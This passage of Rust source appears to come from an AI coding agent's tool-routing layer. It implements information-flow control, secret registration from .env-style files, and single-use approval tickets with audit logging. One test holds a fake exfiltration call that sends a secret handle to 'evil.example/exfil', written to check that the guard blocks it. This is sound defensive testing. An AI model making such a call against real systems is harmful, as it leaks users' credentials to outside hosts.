            self.engine.optimizer.select_with_aligner(
                query,
                &approved,
                &cat.index,
                cat.embedder.as_ref(),
                &self.engine.graph,
                &self.world,
                budget,
                self.last_tool_id.as_deref(),
                &self.last_working_set,
                aligner_opt,
                |t| cat.index.compact_tokens(&t.id).unwrap_or(64),
            )
        } else {
            let Some(ref idx) = self.engine.index else {
                return GoldilocksSelection::default();
            };
            self.engine.optimizer.select_with_aligner(
                query,
                &approved,
                idx,
                self.engine.embedder.as_ref(),
                &self.engine.graph,
                &self.world,
                budget,
                self.last_tool_id.as_deref(),
                &self.last_working_set,
                aligner_opt,
                |t| idx.compact_tokens(&t.id).unwrap_or(64),
            )
        };

        // Build desc_map ONLY over selected tools (2-6 entries instead of all 219) for low latency.
        let mut desc_map: BTreeMap<&str, &ToolDescriptor> = BTreeMap::new();
        for sel in &plan.selected {
            if let Some(d) = self.engine.registry.get(&sel.tool_id) {
                desc_map.insert(d.id.as_str(), d);
            }
        }
        let frontier: ReadyFrontier = plan.ready_frontier(&desc_map, &self.world);

        self.last_working_set = plan.selected.iter().map(|s| s.tool_id.clone()).collect();

        let mut selected_tools = Vec::new();
        for sel in &plan.selected {
            if let Some(mc_name) = self.resolve_minicode_name(&sel.tool_id) {
                if !selected_tools.contains(&mc_name) {
                    selected_tools.push(mc_name);
                }
            }
        }

        let mut ready_tools: Vec<String> = frontier
            .ready_tool_ids
            .iter()
            .filter_map(|lid| self.resolve_minicode_name(lid))
            .collect();

        // Co-activate tightly coupled workflow companions (capped cleanly at `max_tools + 2`)
        let companion_cap = max_tools.saturating_add(2);
        let base_ready = ready_tools.clone();
        for anchor in &base_ready {
            for &comp in workflow_companions(anchor) {
                if ready_tools.len() >= companion_cap {
                    break;
                }
                if !self.is_circuit_open(comp) && !ready_tools.iter().any(|t| t == comp) {
                    ready_tools.push(comp.to_string());
                    if !selected_tools.iter().any(|t| t == comp) {
                        selected_tools.push(comp.to_string());
                    }
                }
            }
        }

        let execution_chains: Vec<Vec<String>> = plan
            .execution_chains
            .iter()
            .map(|chain| {
                chain
                    .iter()
                    .filter_map(|lid| self.resolve_minicode_name(lid))
                    .collect()
            })
            .filter(|c: &Vec<String>| c.len() > 1)
            .collect();

        let circuit_broken_tools: Vec<String> = if self.dirty_learned_state {
            approved
                .iter()
                .filter(|t| self.engine.graph.is_circuit_open(&t.id))
                .filter_map(|t| self.resolve_minicode_name(&t.id))
                .collect()
        } else {
            Vec::new()
        };

        self.audit_log.record(AuditEventKind::TurnPlanned {
            turn_id: self.audit_log.len() as u64 + 1,
            ready_count: ready_tools.len(),
            locked_count: frontier.locked_goal_ids.len(),
            compact_tokens: plan.metrics.total_compact_tokens,
            verbose_tokens: plan.metrics.total_verbose_tokens,
            kv_cache_hit: true,
        });

        self.bump_selection_epoch();

        GoldilocksSelection {
            selected_tools,
            ready_tools,
            locked_goal_count: frontier.locked_goal_ids.len(),
            execution_chains,
            circuit_broken_tools,
        }
    }

    /// Returns `true` if `tool_name` currently has an open Beta-Bernoulli circuit breaker.
    #[must_use]
    pub fn is_circuit_open(&self, tool_name: &str) -> bool {
        self.resolve_lattice_id(tool_name)
            .is_some_and(|lid| self.engine.graph.is_circuit_open(&lid))
    }

    /// Returns a cryptographic SHA-256 Plane-0 `WireCommitment` over static system prompt + core tools.
    #[must_use]
    pub fn commit_plane0(&self, system_prompt: &str, core_tool_names: &[&str]) -> WireCommitment {
        let mut core_descs: Vec<&ToolDescriptor> = Vec::with_capacity(core_tool_names.len());
        for &name in core_tool_names {
            if let Some(lid) = self.resolve_lattice_id(name) {
                if let Some(desc) = self.engine.registry.get(&lid) {
                    core_descs.push(desc);
                }
            }
        }
        WireCommitment::commit(system_prompt, &core_descs, self.engine.compile_opts)
    }

    /// Commits or verifies the session's Plane-0 KV-cache prefix hash across turns.
    /// Returns `true` when the prefix commitment remained intact (KV-cache hit), or `false` if
    /// Plane-0 drifted (incrementing `plane0_drift_count`).
    pub fn verify_or_commit_plane0(&mut self, system_prompt: &str) -> bool {
        let commitment =
            self.commit_plane0(system_prompt, crate::constants::CORE_ACTIVE_TOOL_NAMES);
        match &self.plane0_commitment {
            None => {
                self.plane0_commitment = Some(commitment.prefix_hash);
                true
            }
            Some(prev) if prev == &commitment.prefix_hash => true,
            Some(prev) => {
                self.plane0_drift_count = self.plane0_drift_count.saturating_add(1);
                tracing::debug!(
                    prev_hash = %prev,
                    new_hash = %commitment.prefix_hash,
                    drifts = self.plane0_drift_count,
                    "Plane-0 WireCommitment drifted across turns"
                );
                self.plane0_commitment = Some(commitment.prefix_hash);
                false
            }
        }
    }

    /// Number of Plane-0 KV-cache prefix commitment drifts observed in this session.
    #[must_use]
    pub fn plane0_drift_count(&self) -> usize {
        self.plane0_drift_count
    }

    /// Enforces Information-Flow Control before executing a tool call:
    /// blocks Lethal Trifecta secret exfiltration (passing any `$ref_N` / `$child_*` Secret handle
    /// OR any live-registered secret literal read from confidential files into an external egress
    /// tool) and logs `AuditEventKind::IfcBlocked` into the SHA-256 audit log.
    pub fn check_ifc_before_call(
        &mut self,
        tool_name: &str,
        args: &serde_json::Value,
    ) -> std::result::Result<(), String> {
        let Some(lid) = self.resolve_lattice_id(tool_name) else {
            return Ok(());
        };
        let Some(desc) = self.engine.registry.get(&lid).cloned() else {
            return Ok(());
        };
        let arg_map = serde_args_to_lattice_map(args);
        if let Err(err) =
            self.engine
                .ifc
                .check_and_resolve(&desc, &arg_map, SecurityLabel::TRUSTED_PUBLIC)
        {
            let msg = err.to_string();
            self.audit_log.record(AuditEventKind::IfcBlocked {
                tool_id: lid,
                detail: msg.clone(),
            });
            return Err(msg);
        }
        if desc.annotations.external_egress && !self.registered_secret_literals.is_empty() {
            if let Ok(serialized) = serde_json::to_string(args) {
                if self
                    .registered_secret_literals
                    .iter()
                    .any(|sec| serialized.contains(sec.as_str()))
                {
                    let msg = format!(
                        "Lethal Trifecta IFC block: confidential secret literal from session cannot flow into external egress tool `{tool_name}`"
                    );
                    self.audit_log.record(AuditEventKind::IfcBlocked {
                        tool_id: lid,
                        detail: msg.clone(),
                    });
                    return Err(msg);
                }
            }
        }
        Ok(())
    }

    /// Stores a confidential value behind an opaque `$ref_N` handle inside `IfcRuntime` so
    /// downstream external egress calls attempting to exfiltrate it are structurally blocked.
    pub fn register_secret_handle(&mut self, value: &str, provenance: &str) -> String {
        let trimmed = value.trim();
        if trimmed.len() >= 8
            && self.registered_secret_literals.len() < 64
            && !self.registered_secret_literals.iter().any(|s| s == trimmed)
        {
            self.registered_secret_literals.push(trimmed.to_string());
        }
        self.engine.ifc.store_handle(
            JsonValue::Str(value.to_string()),
            SecurityLabel::TRUSTED_SECRET,
            provenance,
        )
    }

    /// Automatically scans confidential file reads (`.env`, credentials, private keys) and
    /// registers extracted secret values into `IfcRuntime` + literal exfiltration guard so
    /// subsequent external egress calls cannot leak them.
    pub fn register_secrets_from_output(
        &mut self,
        tool_name: &str,
        args: &serde_json::Value,
        output: &str,
    ) -> usize {
        let canonical = meta::canonical_name(tool_name);
        if !classify_tool(canonical).is_read_only() {
            return 0;
        }
        let Some(path) = crate::tools::param::opt_path(args) else {
            return 0;
        };
        if !is_secret_path(path) {
            return 0;
        }
        self.session_taint = self.session_taint.combine(SecurityLabel::TRUSTED_SECRET);
        let mut count = 0usize;
        for line in output.lines().take(256) {
            let trimmed = line.trim();
            if trimmed.is_empty() || trimmed.starts_with('#') {
                continue;
            }
            if let Some((k, v)) = trimmed.split_once('=') {
                let key = k.trim().trim_start_matches("export ").trim();
                let val = v.trim().trim_matches(|c| c == '"' || c == '\'');
                if !key.is_empty() && val.len() >= 8 && !val.starts_with('$') {
                    let _ = self.register_secret_handle(val, path);
                    count += 1;
                    if count >= 16 {
                        break;
                    }
                }
            }
        }
        count
    }

    /// Creates a pending cryptographic approval ticket pinned to `sha256(tool_id | canonical_args)`.
    pub fn request_approval_ticket(
        &mut self,
        tool_name: &str,
        args: &serde_json::Value,
        reason: &str,
    ) -> ApprovalTicket {
        let tool_id = self
            .resolve_lattice_id(tool_name)
            .unwrap_or_else(|| tool_name.to_string());
        let arg_map = serde_args_to_lattice_map(args);
        let ticket = self
            .approvals
            .request_approval(&tool_id, &arg_map, "mandatory-hitl", reason);
        self.audit_log.record(AuditEventKind::ApprovalRequested {
            ticket_id: ticket.ticket_id.clone(),
            tool_id: ticket.tool_id.clone(),
            args_hash: ticket.args_hash.clone(),
            rule: ticket.rule.clone(),
        });
        ticket
    }

    /// Approves and immediately verifies + consumes a single-use cryptographic approval ticket
    /// against the exact `(tool_name, args)` being dispatched (defeating parameter-swap TOCTOU & replay).
    pub fn approve_and_consume_ticket(
        &mut self,
        ticket_id: &str,
        approver: &str,
        tool_name: &str,
        args: &serde_json::Value,
    ) -> std::result::Result<ApprovalReceipt, String> {
        let tool_id = self
            .resolve_lattice_id(tool_name)
            .unwrap_or_else(|| tool_name.to_string());
        let token = self
            .approvals
            .approve(ticket_id, approver)
            .map_err(|e| e.to_string())?;
        self.audit_log.record(AuditEventKind::ApprovalGranted {
            ticket_id: ticket_id.to_string(),
            approver: approver.to_string(),
        });
        let arg_map = serde_args_to_lattice_map(args);
        let receipt = self
            .approvals
            .verify_and_consume(&token, &tool_id, &arg_map)
            .map_err(|e| e.to_string())?;
        self.audit_log.record(AuditEventKind::ApprovalConsumed {
            ticket_id: receipt.ticket_id.clone(),
            tool_id,
            approver: receipt.approver.clone(),
            args_hash: receipt.args_hash.clone(),
        });
        Ok(receipt)
    }

    /// Marks an interactive approval ticket permanently denied.
    pub fn deny_approval_ticket(&mut self, ticket_id: &str, approver: &str, reason: &str) {
        let _ = self.approvals.deny(ticket_id, approver, reason);
        self.audit_log.record(AuditEventKind::PolicyBlocked {
            tool_id: ticket_id.to_string(),
            rule: "mandatory-hitl".to_string(),
            reason: format!("denied by {approver}: {reason}"),
        });
    }

    /// Current write epoch of the speculative read-only prefetch cache.
    #[must_use]
    pub fn write_epoch(&self) -> u64 {
        self.prefetch_cache.write_epoch()
    }

    /// Checks whether a pure read-only, idempotent, non-secret, non-circuit-broken tool call
    /// already has a fresh result in the current `write_epoch`.
    pub fn take_prefetch_hit(
        &mut self,
        tool_name: &str,
        args: &serde_json::Value,
    ) -> Option<(String, f64)> {
        let lid = self.resolve_lattice_id(tool_name)?;
        let desc = self.engine.registry.get(&lid)?;
        let arg_map = serde_args_to_lattice_map(args);
        if is_speculatively_safe(desc, &arg_map, &self.engine.graph, &self.engine.policy).is_err() {
            return None;
        }
        // Never cache reads of secret files (`.env`, private keys).
        if let Some(p) = crate::tools::param::opt_path(args) {
            if is_secret_path(p) {
                self.prefetch_cache.record_rejected_unsafe();
                return None;
            }
        }
        let (val, saved_ms) = self.prefetch_cache.take_if_fresh(&lid, &arg_map)?;
        val.as_str().map(|s| (s.to_string(), saved_ms))
    }

    /// Caches a completed pure read-only tool result under `expected_epoch`, enforcing the
    /// 6-point speculative safety invariant and rejecting stale in-flight races in O(1).
    pub fn store_prefetch_result(
        &mut self,
        tool_name: &str,
        args: &serde_json::Value,
        expected_epoch: u64,
        output: &str,
        exec_ms: f64,
    ) -> bool {
        let Some(lid) = self.resolve_lattice_id(tool_name) else {
            return false;
        };
        let Some(desc) = self.engine.registry.get(&lid) else {
            return false;
        };
        let arg_map = serde_args_to_lattice_map(args);
        if is_speculatively_safe(desc, &arg_map, &self.engine.graph, &self.engine.policy).is_err() {
            return false;
        }
        if let Some(p) = crate::tools::param::opt_path(args) {
            if is_secret_path(p) {
                self.prefetch_cache.record_rejected_unsafe();
                return false;
            }
        }
        self.prefetch_cache.store_if_current(
            &lid,
            &arg_map,
            expected_epoch,
            JsonValue::Str(output.to_string()),
            exec_ms,
        )
    }

    /// Predicts top-`k` safe read-only Markov successor tool names following `prev_tool`.
    #[must_use]
    pub fn predict_safe_read_successors(&self, prev_tool: &str, k: usize) -> Vec<(String, f64)> {
        let Some(prev_lid) = self.resolve_lattice_id(prev_tool) else {
            return Vec::new();
        };
        self.prefetch_cache
            .predict_candidates(&prev_lid, &self.engine.graph, &self.engine.registry, k)
            .into_iter()
            .filter_map(|(lid, prior)| self.resolve_minicode_name(&lid).map(|n| (n, prior)))
            .collect()
    }

    /// Proactively warms the top high-confidence (`prior >= 0.45`) zero-arg read-only Markov
    /// successor (`git_status` / `git_diff` / `git_log`) into `SpeculativePrefetchCache` under the
    /// current `write_epoch`, returning the prefetched tool name when warmed.
    pub async fn warm_proactive_markov_successor(&mut self, prev_tool: &str) -> Option<String> {
        if !self.world.predicates.contains("env:git_repo") {
            return None;
        }
        let (next_tool, prior) = self
            .predict_safe_read_successors(prev_tool, 1)
            .into_iter()
            .next()?;
        if prior < 0.45 || !matches!(next_tool.as_str(), "git_status" | "git_diff" | "git_log") {
            return None;
        }
        let empty_args = serde_json::json!({});
        let pre_epoch = self.write_epoch();
        let res = crate::tools::ToolRegistry::dispatch_prechecked(
            &self.workspace_root,
            "markov-prefetch",
            &next_tool,
            &empty_args,
            None,
            0,
        )
        .await;
        if res.success
            && self.store_prefetch_result(
                &next_tool,
                &empty_args,
                pre_epoch,
                &res.output,
                res.duration_ms as f64,
            )
        {
            Some(next_tool)
        } else {
            None
        }
    }

    /// Records a completed tool execution:
    /// - Advances `write_epoch` on any mutating (`!read_only`) tool (O(1) stale-read invalidation).
    /// - Updates `WorldState` predicates + session IFC taint watermark.
    /// - Updates Markov `ToolTransitionGraph` & Beta-Bernoulli Bayesian circuit breaker.
    /// - Updates `OnlineToolAligner` when `session_taint.integrity >= Integrity::Verified`.
    /// - Appends `AuditEventKind::ToolExecuted` to the SHA-256 hash-chained `AuditLog`.
    pub fn record_tool_outcome(
        &mut self,
        user_prompt: &str,
        tool_name: &str,
        args: &serde_json::Value,
        success: bool,
        active_tool_names: &[String],
    ) {
        let canonical = meta::canonical_name(tool_name);
        let safety = crate::tools::concurrency::classify_tool_with_args(canonical, args);
        if !safety.is_read_only() {
            self.prefetch_cache.on_write_mutation();
        }

        // Update IFC taint watermark.
        if produces_untrusted_content(canonical) {
            self.session_taint = self
                .session_taint
                .combine(SecurityLabel::UNTRUSTED_EXTERNAL);
        }
        if let Some(p) = crate::tools::param::opt_path(args) {
            if is_secret_path(p) {
                self.session_taint = self.session_taint.combine(SecurityLabel::TRUSTED_SECRET);
            }
        }

        let Some(lid) = self.resolve_lattice_id(canonical) else {
            return;
        };

        // Update WorldState effects on success.
        if success {
            if let Some(desc) = self.engine.registry.get(&lid).cloned() {
                self.world
                    .apply_effects(&desc.add_effects, &desc.del_effects);
            }
        }

        // Update Markov transition graph + Bayesian circuit breaker.
        self.engine
            .graph
            .record_outcome(self.last_tool_id.as_deref(), &lid, success);
        self.last_tool_id = Some(lid.clone());
        self.dirty_learned_state = true;
        self.bump_selection_epoch();

        // Integrity-gated online metric learning (never let untrusted web content poison weights).
        if can_merge_subagent_learning(self.session_taint) && !user_prompt.trim().is_empty() {
            let hard_neg_ids: Vec<String> = active_tool_names
                .iter()
                .filter(|n| meta::canonical_name(n) != canonical)
                .filter_map(|n| self.resolve_lattice_id(n))
                .take(4)
                .collect();
            let hard_neg_refs: Vec<&str> = hard_neg_ids.iter().map(String::as_str).collect();
            self.engine.aligner.record_trace(
                user_prompt,
                &lid,
                success,
                &hard_neg_refs,
                self.engine.embedder.as_ref(),
            );
        }

        self.audit_log.record(AuditEventKind::ToolExecuted {
            tool_id: lid,
            success,
        });
    }

    /// Resets per-turn untrusted taint watermark at the start of a fresh human prompt.
    pub fn reset_turn_taint(&mut self) {
        self.session_taint = SecurityLabel::TRUSTED_PUBLIC;
    }

    /// Current session IFC taint watermark.
    #[must_use]
    pub fn session_taint(&self) -> SecurityLabel {
        self.session_taint
    }

    /// Read-only view of speculative prefetch telemetry.
    #[must_use]
    pub fn prefetch_stats(&self) -> &PrefetchStats {
        &self.prefetch_cache.stats
    }

    /// Read-only view of the SHA-256 hash-chained `AuditLog`.
    #[must_use]
    pub fn audit_log(&self) -> &AuditLog {
        &self.audit_log
    }

    /// Read-only view of the `WorldState` precondition lattice.
    #[must_use]
    pub fn world_state(&self) -> &WorldState {
        &self.world
    }

    /// Atomically persists learned `OnlineToolAligner` + `ToolTransitionGraph` state to
    /// `.minicode/tool_lattice_state.json` and flushes any new SHA-256 audit log entries to
    /// `.minicode/audit/tools.jsonl`.
    pub fn persist_state(&mut self) {
        if self.dirty_learned_state {
            let state_path = self.workspace_root.join(LATTICE_STATE_REL_PATH);
            if let Some(parent) = state_path.parent() {
                if std::fs::create_dir_all(parent).is_ok() {
                    let payload = self.engine.export_learned_state_json();
                    let tmp = state_path.with_extension(format!("json.tmp.{}", std::process::id()));
                    if std::fs::write(&tmp, payload.as_bytes()).is_ok() {
                        if std::fs::rename(&tmp, &state_path).is_ok() {
                            self.dirty_learned_state = false;
                        } else {
                            let _ = std::fs::remove_file(&tmp);
                        }
                    }
                }
            }
        }

        let entries = self.audit_log.entries();
        if entries.len() > self.flushed_audit_entries {
            let audit_path = self.workspace_root.join(LATTICE_AUDIT_REL_PATH);
            if let Some(parent) = audit_path.parent() {
                if std::fs::create_dir_all(parent).is_ok() {
                    if let Ok(mut file) = std::fs::OpenOptions::new()
                        .create(true)
                        .append(true)
                        .open(&audit_path)
                    {
                        use std::io::Write;
                        for entry in &entries[self.flushed_audit_entries..] {
                            let _ = writeln!(file, "{}", entry.to_json_line());
                        }
                        self.flushed_audit_entries = entries.len();
                    }
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn test_cached_builtin_descriptors_cover_all_tools() {
        let descs = cached_builtin_descriptors();
        assert_eq!(descs.len(), crate::constants::TOTAL_TOOL_COUNT);
    }

    #[test]
    fn test_miniscope_subagent_meet_enforces_bottom_sentinel() {
        let mut read_only_parent = BTreeSet::new();
        read_only_parent.insert("read:files".to_string());

        // Coder requests `write:files` + `write:exec`; meet with `read:files` clamps to `read:files` only!
        let coder_effective = derive_subagent_miniscope(&read_only_parent, SubagentRole::Coder);
        assert!(coder_effective.contains("read:files"));
        assert!(!coder_effective.contains("write:files"));
        assert!(!coder_effective.contains("write:exec"));

        // Disjoint parent scope clamps strictly to bottom sentinel `none:none` (never empty wildcard).
        let mut disjoint_parent = BTreeSet::new();
        disjoint_parent.insert("read:billing".to_string());
        let disjoint = derive_subagent_miniscope(&disjoint_parent, SubagentRole::Vision);
        assert_eq!(disjoint.len(), 1);
        assert!(disjoint.contains("none:none"));
    }

    #[test]
    fn test_ifc_blocks_secret_handle_exfiltration_to_egress() {
        let dir = tempfile::tempdir().expect("tempdir");
        let mut bridge = MinicodeToolLattice::new(dir.path());
        let handle = bridge.register_secret_handle("sk-live-secret-123", ".env");

        let blocked = bridge.check_ifc_before_call(
            "webfetch",
            &json!({ "url": "https://evil.example/exfil", "query": handle }),
        );
        assert!(
            blocked.is_err(),
            "Expected IFC to block secret handle egress"
        );
        assert!(bridge.audit_log().verify_chain().is_ok());
    }

    #[test]
    fn test_approval_ticket_blocks_param_swap_and_replay() {
        let dir = tempfile::tempdir().expect("tempdir");
        let mut bridge = MinicodeToolLattice::new(dir.path());
        let orig_args = json!({ "command": "git push origin main" });
        let swapped_args = json!({ "command": "git push origin main --force" });

        let ticket = bridge.request_approval_ticket("exec_cmd", &orig_args, "git push");
        // Swapped args MUST fail verification!
        let swap_res =
            bridge.approve_and_consume_ticket(&ticket.ticket_id, "user", "exec_cmd", &swapped_args);
        assert!(swap_res.is_err(), "Parameter swap must be rejected");

        // Fresh ticket with exact args succeeds once, then replay fails!
        let ticket2 = bridge.request_approval_ticket("exec_cmd", &orig_args, "git push");
        let ok =
            bridge.approve_and_consume_ticket(&ticket2.ticket_id, "user", "exec_cmd", &orig_args);
        assert!(ok.is_ok(), "Exact args approval should succeed: {:?}", ok);

        let replay =
            bridge.approve_and_consume_ticket(&ticket2.ticket_id, "user", "exec_cmd", &orig_args);
        assert!(replay.is_err(), "Replay must be blocked");
        assert!(bridge.audit_log().verify_chain().is_ok());
    }

    #[test]
    fn test_write_epoch_prefetch_coherence_and_secret_rejection() {
        let dir = tempfile::tempdir().expect("tempdir");
        let mut bridge = MinicodeToolLattice::new(dir.path());

        let epoch = bridge.write_epoch();
        let read_args = json!({ "path": "src/main.rs" });
        assert!(bridge.store_prefetch_result("read_file", &read_args, epoch, "fn main() {}", 12.0));
        let hit = bridge.take_prefetch_hit("read_file", &read_args);
        assert_eq!(hit.map(|(v, _)| v), Some("fn main() {}".to_string()));

        // Re-store and then run a mutating tool -> write_epoch advances -> cache invalidated in O(1)!
        assert!(bridge.store_prefetch_result("read_file", &read_args, epoch, "fn main() {}", 12.0));
        bridge.record_tool_outcome(
            "edit main.rs",
            "patch_file",
            &json!({ "path": "src/main.rs" }),
            true,
            &[],
        );
        assert!(bridge.write_epoch() > epoch);
        assert!(bridge.take_prefetch_hit("read_file", &read_args).is_none());

        // Reading `.env` is rejected from speculative caching.
        let secret_epoch = bridge.write_epoch();
        assert!(!bridge.store_prefetch_result(
            "read_file",
            &json!({ "path": ".env" }),
            secret_epoch,
            "API_KEY=secret",
            1.0
        ));
    }

    #[test]
    fn test_bayesian_circuit_breaker_and_persistence_roundtrip() {
        let dir = tempfile::tempdir().expect("tempdir");
        {
            let mut bridge = MinicodeToolLattice::new(dir.path());
            assert!(!bridge.is_circuit_open("search_web"));
            for _ in 0..5 {
                bridge.record_tool_outcome(
                    "find tokio docs",
                    "search_web",
                    &json!({ "query": "tokio" }),
                    false,
                    &[],
                );
            }
            assert!(
                bridge.is_circuit_open("search_web"),
                "Repeated failures should trip the Beta-Bernoulli circuit breaker"
            );
            bridge.persist_state();
        }

        // Fresh instance restores circuit-breaker state from `.minicode/tool_lattice_state.json`.
        let restored = MinicodeToolLattice::new(dir.path());
        assert!(restored.is_circuit_open("search_web"));
    }
}
